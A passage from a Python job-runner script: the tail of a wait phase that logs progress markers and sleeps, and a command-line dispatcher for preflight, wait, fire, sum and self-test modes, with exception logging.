    emit("markers_wait.jsonl", {"stage": "WAIT", "now": iso(), "left": round(left, 1), "ep": nowt})
    if left <= 0:
        print("WAIT_DONE left=%.0f" % left, flush=True)
        return
    d = min(535.0, left)
    print("WAIT_SLEEP %.1fs left=%.1fs" % (d, left), flush=True)
    time.sleep(d)
    emit("markers_wait.jsonl", {"stage": "WAIT_SLEEP", "slept": round(d, 1), "ep": now()})


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "preflight"
    os.makedirs(OUT_DIR, exist_ok=True)
    if mode == "preflight":
        phase_preflight()
    elif mode == "wait":
        phase_wait()
    elif mode == "fire":
        phase_fire()
    elif mode == "sum":
        phase_sum()
    elif mode == "parseselftest":
        n, f = parse_selftest()
        sys.exit(0 if f == 0 else 1)
    elif mode == "selftest":
        n, f = parse_selftest()
        print("SELFTEST parse cases=%d fails=%d" % (n, f), flush=True)
        sys.exit(0 if f == 0 else 1)
    else:
        raise SystemExit("unknown mode %s" % mode)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception:
        traceback.print_exc()
        emit("markers_fire.jsonl", {"stage": "RUNNER_EXC", "tb": traceback.format_exc()[-1800:], "ep": now()})
        sys.exit(1)
